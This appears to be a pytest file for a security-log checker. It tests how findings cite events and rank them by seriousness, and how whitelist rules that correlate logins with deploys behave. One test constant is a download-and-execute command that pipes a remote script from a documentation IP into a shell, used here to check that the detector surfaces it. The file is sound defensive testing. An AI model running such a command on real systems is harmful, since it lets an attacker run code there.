"""What a finding cites when it rests on more events than it lists, and that nothing hides in a
flood of them (checker/checks/citing.py)."""

from datetime import timedelta

import pytest
import test_checks_web as w
from test_checks import ev
from test_checks_login_hours import START, context, office_hours

from checker.checks.accounts import login_hours
from checker.checks.citing import MAX_CITED, cite
from checker.checks.web import seriousness
from checker.correlate import cites_every_event, correlated
from checker.events import Event
from checker.report import excerpts, partly_cited
from checker.whitelist import Correlation

BAD = "sh -c id; curl -s http://203.0.113.9/x | sh"


def starts(n, bad=None, argv=lambda n: "sh -c id"):
    events = [w.exec_(i, 33, "/usr/bin/dash", argv(i)) for i in range(n)]
    if bad is not None:
        events[bad] = w.exec_(bad, 33, "/usr/bin/dash", BAD)
    return events


def card(finding, events):
    return [e["text"] for e in excerpts(finding.as_dict(), events, w.snap(None), {})]


@pytest.mark.parametrize("argv", [lambda n: "sh -c id", lambda n: f"sh -c id; uname -{n}"])
@pytest.mark.parametrize("size", [10, 51, 200, 1000])
def test_the_worst_command_in_a_flood_is_cited_shown_and_the_example(argv, size):
    for place in (0, size // 2, size - 1):
        events = starts(size, place, argv)
        [found] = w.history(events)
        assert found.evidence[0] == {"event": place} and found.summary.endswith("e.g. " + BAD)
        assert "curl" in card(found, events)[0]
        assert len(found.evidence) + found.uncited == size


def test_the_card_says_how_many_events_are_listed():
    events = starts(200, 100)
    [found] = w.history(events)
    assert len(found.evidence) == MAX_CITED and found.uncited == 150
    assert card(found, events)[-2:] == [
        "… and 45 more",
        "50 of 200 logged events are listed, the most serious first.",
    ]
    [few] = w.history(starts(50))
    assert few.uncited == 0 and partly_cited(few.as_dict()) is None
    for odd in (None, "9", True, -1):
        assert partly_cited({"evidence": [], "uncited": odd}) is None


def test_one_of_each_kind_then_the_first_and_the_newest():
    events = [ev("mail.sent", n, recipient=f"r{n % 30}") for n in range(300)]
    refs, left = cite(enumerate(events))
    cited = [r["event"] for r in refs]
    assert len(set(cited)) == MAX_CITED and left == 250
    assert {events[i].fields["recipient"] for i in cited[:30]} == {f"r{n}" for n in range(30)}
    assert set(range(30, 40)) | set(range(290, 300)) <= set(cited)


def test_more_kinds_than_fit_come_from_both_ends():
    refs, left = cite(enumerate(ev("mail.sent", n, recipient=f"r{n}") for n in range(500)))
    cited = sorted(r["event"] for r in refs)
    assert cited == [*range(25), *range(475, 500)] and left == 450


def test_a_rarer_kind_goes_before_a_common_one_as_serious():
    events = starts(100)
    events[50] = w.exec_(50, 33, "/usr/bin/dash", "sh -c id; whoami")
    assert cite(enumerate(events), seriousness)[0][0] == {"event": 50}


def test_requests_that_carry_an_attack_or_send_data_come_first():
    plain, posted = w.request(0, "/a.php", 200), w.request(0, "/a.php", 200)
    posted.fields["method"] = "POST"
    attack = w.request(0, "/a.php", 200, attacks=["traversal"])
    refused = w.request(0, "/a.php", 403, attacks=["traversal"])
    assert seriousness(attack) > seriousness(refused) == seriousness(posted) > seriousness(plain)
    events = [plain] * 100 + [posted] + [plain] * 100 + [attack] + [plain] * 100
    refs, _ = cite(enumerate(events), seriousness)
    assert refs[:2] == [{"event": 201}, {"event": 100}]


def test_nothing_to_cite():
    assert cite([]) == ([], 0)


# --- What a whitelist rule may say of every event ---------------------------------------------


def odd_logins(n, deploys):
    """`n` logins at 02:00, the first `deploys` each followed by a deploy."""
    base, events = START + timedelta(days=31, hours=2), []
    for i in range(n):
        at = (base + timedelta(minutes=i)).isoformat()
        fields = {"user": "jch", "address": "192.0.2.5", "port": 2000 + i}
        events.append(Event(at, at, "auth_journal", "ssh.login.accepted", fields))
    for i in range(deploys):
        at = (base + timedelta(minutes=i, seconds=5)).isoformat()
        fields = {"journal_comm": "sudo", "journal_uid": "0", "user": "jch",
                  "command": "/usr/bin/git pull", "runas": "jch"}  # fmt: skip
        events.append(Event(at, at, "system_journal", "sudo.command", fields))
    return events


DEPLOY = Correlation(event="sudo.command", within="30s", command="/usr/bin/git pull")


@pytest.mark.parametrize("n", [5, 25, 59])
def test_every_login_needs_its_deploy_however_many_there_are(n):
    for deploys, hidden in ((n, True), (n - 1, False)):
        events = odd_logins(n, deploys)
        [found] = login_hours(context(events, earlier=office_hours()))
        assert len(found.evidence) == n and found.uncited == 0
        assert correlated(DEPLOY, found.as_dict(), events) is hidden


def test_a_finding_that_leaves_events_out_has_no_partner_for_each():
    events = odd_logins(5, 5)
    finding = {"evidence": [{"event": i} for i in range(5)], "uncited": 0}
    assert correlated(DEPLOY, finding, events)
    for left_out in (1, True, "0", None):
        # Not a count: judged as one stored before there was one, by how many it cites.
        many = {"evidence": [{"event": 0}] * 20, "uncited": left_out}
        assert not cites_every_event(many) and not correlated(DEPLOY, many, events)
    assert not correlated(DEPLOY, {**finding, "uncited": 1}, events)
    assert cites_every_event({"evidence": [{"event": 0}] * 19})
    assert cites_every_event({"evidence": [{"event": 0}] * 90, "uncited": 0})


def test_mail_from_a_web_account_counts_what_it_leaves_out():
    events = [ev("mail.submitted", n, user="www-data", queue_id=f"q{n}") for n in range(80)]
    [found] = w.of(w.run(events, w.snap(None, accounts=w.ACCOUNTS)), "mail.web_user")
    assert (len(found.evidence), found.uncited) == (50, 30)
    assert found.evidence[-1] == {"event": 79}  # the newest too


def test_the_page_says_it_too_once():
    from checker.snapshot import Snapshot
    from checker.web.wording import _with_excerpts

    events = starts(200, 100)
    [found] = w.history(events)
    shown = _with_excerpts(found.as_dict(), events, w.snap(None), {}, excerpts, Snapshot, set())
    assert [e["text"] for e in shown["excerpts"]][-2:] == [
        "… and 45 more",
        "50 of 200 logged events are listed, the most serious first.",
    ]
    assert len(shown["excerpts"]) == 7 and "curl" in shown["excerpts"][0]["text"]
